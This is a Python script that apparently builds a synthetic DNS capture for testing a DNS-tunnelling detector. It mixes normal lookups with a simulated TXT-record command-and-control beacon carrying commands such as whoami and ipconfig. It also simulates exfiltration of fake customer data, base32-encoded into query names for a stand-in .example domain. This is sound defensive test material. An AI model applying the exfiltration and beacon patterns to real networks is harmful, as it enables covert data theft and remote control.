"""Build samples/dns_tunnel_story.pcap: one synthetic hour of DNS on a small office network.

Everything is invented. Clients use 10.20.0.0/24 and 2001:db8::/32 (documentation range); the
attacker domains use the reserved .example top-level domain; the "stolen" file is fake data.

What is in the capture (2026-12-01, 02:00 to 03:00 UTC, resolver 10.20.0.2):
  * normal browsing from six workstations (A/AAAA lookups of common sites, CDN names, a TCP query,
    an IPv6 client, reverse lookups) -> must score low
  * 10.20.0.12 asks an antivirus cloud for file-hash reputation (hex labels, A records)
    -> a realistic false positive that the allowlist exists for
  * 10.20.0.41 runs a C2 beacon: a TXT query every ~30 s, hex IDs in the name, base64 commands
    in the TXT answers -> DNS command and control
  * 10.20.0.66 exfiltrates a fake customer export, base32-encoded into 350 A queries in about 4 minutes
    -> DNS exfiltration; the tool should recover the file
  * one malformed DNS payload -> must be counted, never crash the run

Run:  python samples/generate_sample.py [output.pcap]   (deterministic: same bytes every time)
"""

from __future__ import annotations

import base64
import random
import struct
import sys
from datetime import datetime, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from dns_tunnel_hunter.dns import build_query, build_response, txt_rdata  # noqa: E402
from dns_tunnel_hunter.pcap import write_pcap  # noqa: E402

OUT = Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).with_name("dns_tunnel_story.pcap")
T0 = datetime(2026, 12, 1, 2, 0, tzinfo=timezone.utc).timestamp()
RESOLVER, RESOLVER6 = "10.20.0.2", "2001:db8:20::2"
rng = random.Random(1337)


# ------------------------------------------------------------------ packet building

def _checksum(data: bytes) -> int:
    if len(data) % 2:
        data += b"\x00"
    total = sum(struct.unpack(f"!{len(data) // 2}H", data))
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return ~total & 0xFFFF


def _ip4(addr: str) -> bytes:
    return bytes(int(x) for x in addr.split("."))


def _ip6(addr: str) -> bytes:
    import ipaddress
    return ipaddress.IPv6Address(addr).packed


def _mac(host: str) -> bytes:
    return b"\x02\x00\x5e" + bytes([0x10, 0x00, sum(map(ord, host)) % 256])


def ether(src: str, dst: str, payload: bytes, ethertype: int) -> bytes:
    return _mac(dst) + _mac(src) + struct.pack("!H", ethertype) + payload


def udp4(src: str, dst: str, sport: int, dport: int, data: bytes) -> bytes:
    udp_len = 8 + len(data)
    pseudo = _ip4(src) + _ip4(dst) + struct.pack("!BBH", 0, 17, udp_len)
    udp = struct.pack("!HHHH", sport, dport, udp_len, 0) + data
    udp = udp[:6] + struct.pack("!H", _checksum(pseudo + udp) or 0xFFFF) + udp[8:]
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + udp_len, rng.randrange(65536), 0, 64, 17, 0, _ip4(src), _ip4(dst))
    ip = ip[:10] + struct.pack("!H", _checksum(ip)) + ip[12:]
    return ether(src, dst, ip + udp, 0x0800)


def udp6(src: str, dst: str, sport: int, dport: int, data: bytes) -> bytes:
    udp_len = 8 + len(data)
    pseudo = _ip6(src) + _ip6(dst) + struct.pack("!I3xB", udp_len, 17)
    udp = struct.pack("!HHHH", sport, dport, udp_len, 0) + data
    udp = udp[:6] + struct.pack("!H", _checksum(pseudo + udp) or 0xFFFF) + udp[8:]
    ip = struct.pack("!IHBB16s16s", 0x60000000, udp_len, 17, 64, _ip6(src), _ip6(dst))
    return ether(src, dst, ip + udp, 0x86DD)


def tcp4(src: str, dst: str, sport: int, dport: int, data: bytes, seq: int) -> bytes:
    hdr = struct.pack("!HHIIBBHHH", sport, dport, seq, 1, 5 << 4, 0x18, 64240, 0, 0)
    pseudo = _ip4(src) + _ip4(dst) + struct.pack("!BBH", 0, 6, len(hdr) + len(data))
    hdr = hdr[:16] + struct.pack("!H", _checksum(pseudo + hdr + data)) + hdr[18:]
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 40 + len(data), rng.randrange(65536), 0x4000, 64, 6, 0, _ip4(src), _ip4(dst))
    ip = ip[:10] + struct.pack("!H", _checksum(ip)) + ip[12:]
    return ether(src, dst, ip + hdr + data, 0x0800)


packets: list[tuple[float, bytes]] = []


def exchange(ts: float, client: str, name: str, qtype: str = "A", answers: list[bytes] | None = None,
             rcode: int = 0, v6: bool = False) -> None:
    """A query and, 4-30 ms later, the resolver's answer."""
    tid, sport = rng.randrange(65536), rng.randrange(49152, 65535)
    if answers is None:
        answers = [bytes([93, 184, rng.randrange(256), rng.randrange(1, 255)])] if qtype == "A" else \
                  [_ip6(f"2001:db8:{rng.randrange(65536):x}::{rng.randrange(1, 65535):x}")] if qtype == "AAAA" else []
    q, r = build_query(tid, name, qtype), build_response(tid, name, qtype, answers, rcode)
    rtt = rng.uniform(0.004, 0.030)
    if v6:
        packets.append((ts, udp6(client, RESOLVER6, sport, 53, q)))
        packets.append((ts + rtt, udp6(RESOLVER6, client, 53, sport, r)))
    else:
        packets.append((ts, udp4(client, RESOLVER, sport, 53, q)))
        packets.append((ts + rtt, udp4(RESOLVER, client, 53, sport, r)))


# ------------------------------------------------------------------ 1. normal traffic

NORMAL = ["www.google.com", "www.microsoft.com", "login.microsoftonline.com", "outlook.office365.com",
          "teams.microsoft.com", "github.com", "api.github.com", "www.youtube.com", "i.ytimg.com",
          "en.wikipedia.org", "fonts.googleapis.com", "cdn.jsdelivr.net", "www.bbc.co.uk",
          "apspace.apu.edu.my", "lms2.apu.edu.my", "www.linkedin.com", "update.googleapis.com",
          "ocsp.digicert.com", "ctldl.windowsupdate.com", "settings-win.data.microsoft.com"]
CDN = ["d3k9x2m4p7q1ab.cloudfront.net", "d1f5h8j2l6n9qr.cloudfront.net", "e6858.dscx.akamaiedge.net"]

for host in range(11, 17):
    client = f"10.20.0.{host}"
    ts = T0 + rng.uniform(0, 40)
    while ts < T0 + 3600:
        name = rng.choice(NORMAL) if rng.random() > 0.08 else rng.choice(CDN)
        exchange(ts, client, name, "A")
        if rng.random() < 0.5:
            exchange(ts + 0.001, client, name, "AAAA")
        ts += rng.expovariate(1 / 25)
    exchange(T0 + rng.uniform(0, 3600), client, f"{host}.0.20.10.in-addr.arpa", "PTR", [])

# an IPv6-only lookup pattern from one laptop
for i in range(30):
    exchange(T0 + 100 + i * 110, "2001:db8:20::77", rng.choice(NORMAL), "AAAA", v6=True)

# one large answer retried over TCP (DNS over TCP, port 53)
tq = build_query(0x4242, "dnssec-test.github.com", "TXT")
packets.append((T0 + 1200, tcp4("10.20.0.13", RESOLVER, 50123, 53, struct.pack("!H", len(tq)) + tq, 1000)))

# ------------------------------------------------------------------ 2. benign look-alike: AV hash reputation

ts = T0 + 120
for i in range(14):
    digest = "%040x" % rng.getrandbits(160)
    ts += rng.uniform(20, 380)                 # files are opened whenever the user opens them
    exchange(ts, "10.20.0.12", f"{digest}.rep.av-cloud.example", "A", [b"\x7f\x00\x00\x01"])

# ------------------------------------------------------------------ 3. C2 beacon over TXT (10.20.0.41)

COMMANDS = [b"noop"] * 9 + [b"sleep 30", b"whoami", b"ipconfig /all", b"dir C:\\Users\\Public"]
session = "%04x" % rng.getrandbits(16)
ts = T0 + 30
while ts < T0 + 3600:
    beacon_id = "%016x" % rng.getrandbits(64)
    cmd = base64.b64encode(rng.choice(COMMANDS))
    exchange(ts, "10.20.0.41", f"{beacon_id}.{session}.c2.telemetry-sync.example", "TXT", [txt_rdata(cmd)])
    ts += 30 + rng.uniform(-3, 3)

# ------------------------------------------------------------------ 4. exfiltration (10.20.0.66)

rows = ["customer_id,full_name,email,city,card_last4"]
first = ["Amina", "Yusuf", "Hodan", "Farah", "Leila", "Omar", "Nadia", "Idris", "Sara", "Ali"]
last = ["Hassan", "Ahmed", "Warsame", "Ibrahim", "Osman", "Abdi", "Daher", "Musa"]
for i in range(1, 181):
    f, l = rng.choice(first), rng.choice(last)
    rows.append(f"C{10000 + i},{f} {l},{f.lower()}.{l.lower()}{i}@example.com,Demo City,{rng.randrange(10000):04d}")
secret = ("# FAKE DATA - synthetic sample for dns-tunnel-hunter\n" + "\n".join(rows) + "\n").encode()
encoded = base64.b32encode(secret).decode().rstrip("=").lower()
chunks = [encoded[i:i + 50] for i in range(0, len(encoded), 50)]
ts = T0 + 31 * 60
for seq, chunk in enumerate(chunks):
    exchange(ts, "10.20.0.66", f"{chunk}.k7.x.cloudsync-update.example", "A", [b"\x0a\x00\x00\x01"])
    ts += rng.uniform(0.4, 1.0)

# ------------------------------------------------------------------ 5. a malformed DNS payload

packets.append((T0 + 1800.5, udp4("10.20.0.15", RESOLVER, 51515, 53, b"\x13\x37\xff\xff" + b"\xff" * 20)))

packets.sort(key=lambda p: p[0])
n = write_pcap(OUT, packets)
if __name__ == "__main__":
    print(f"wrote {OUT.name}: {n} frames, exfil payload {len(secret)} bytes in {len(chunks)} queries")
